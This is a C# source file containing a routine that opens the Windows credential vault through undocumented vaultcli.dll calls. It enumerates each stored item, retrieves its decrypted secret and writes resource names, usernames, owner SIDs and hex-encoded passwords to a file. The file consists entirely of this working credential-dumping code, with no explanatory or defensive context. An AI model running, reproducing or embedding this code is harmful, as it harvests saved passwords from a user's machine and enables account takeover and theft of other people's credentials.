using System;
using System.Runtime.InteropServices;
using System.Text;
using System.IO;
public class VaultBinSid {
  [DllImport("vaultcli.dll")] static extern int VaultOpenVault(ref Guid guid, uint flags, out IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultCloseVault(ref IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultEnumerateItems(IntPtr h, int flags, out int count, out IntPtr items);
  [DllImport("vaultcli.dll")] static extern int VaultGetItem(IntPtr h, ref Guid schemaId, IntPtr pResource, IntPtr pIdentity, IntPtr pPackageSid, IntPtr hwnd, uint dwFlags, out IntPtr item);
  [DllImport("vaultcli.dll")] static extern int VaultFree(IntPtr p);
  [DllImport("advapi32.dll", CharSet=CharSet.Unicode)] static extern bool ConvertSidToStringSidW(IntPtr Sid, out IntPtr StringSid);
  [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr hMem);

  static string ReadElemStr(IntPtr e) {
    if (e == IntPtr.Zero) return "";
    IntPtr sp = Marshal.ReadIntPtr(IntPtr.Add(e, 16));
    return sp == IntPtr.Zero ? "" : (Marshal.PtrToStringUni(sp) ?? "");
  }

  public static void Run(string path) {
    File.WriteAllText(path, "");
    Guid vg = new Guid("4BF4C442-9B8A-41A0-B380-DD4A704DDB28");
    IntPtr h;
    VaultOpenVault(ref vg, 0, out h);
    int count; IntPtr items;
    VaultEnumerateItems(h, 512, out count, out items);
    for (int i = 0; i < count; i++) {
      IntPtr cur = IntPtr.Add(items, i * 80);
      Guid schema = (Guid)Marshal.PtrToStructure(cur, typeof(Guid));
      IntPtr pRes = Marshal.ReadIntPtr(cur, 24);
      IntPtr pId = Marshal.ReadIntPtr(cur, 32);
      IntPtr pSidElem = Marshal.ReadIntPtr(cur, 48);
      IntPtr pSid = pSidElem != IntPtr.Zero ? Marshal.ReadIntPtr(pSidElem, 16) : IntPtr.Zero;
      string res = ReadElemStr(pRes);
      string idn = ReadElemStr(pId);
      string sidStr = "";
      if (pSid != IntPtr.Zero) {
        IntPtr ss;
        if (ConvertSidToStringSidW(pSid, out ss)) { sidStr = Marshal.PtrToStringUni(ss); LocalFree(ss); }
      }
      IntPtr pwItem;
      int hr = VaultGetItem(h, ref schema, pRes, pId, pSid, IntPtr.Zero, 0, out pwItem);
      string cred = "";
      if (pwItem != IntPtr.Zero) {
        IntPtr pAuth = Marshal.ReadIntPtr(pwItem, 40);
        cred = ReadElemStr(pAuth);
        VaultFree(pwItem);
      }
      File.AppendAllText(path, "ITEM " + i + " SID=" + sidStr + "\n  RES=" + res + "\n  ID=" + idn + "\n  hr=" + hr.ToString("x8") + " credLen=" + cred.Length + "\n");
      if (cred.Length > 0) {
        File.AppendAllText(path, "  CRED_ASCII_HEX=" + BitConverter.ToString(Encoding.UTF8.GetBytes(cred)).Replace("-", "") + "\n");
      }
    }
    VaultCloseVault(ref h);
  }
}
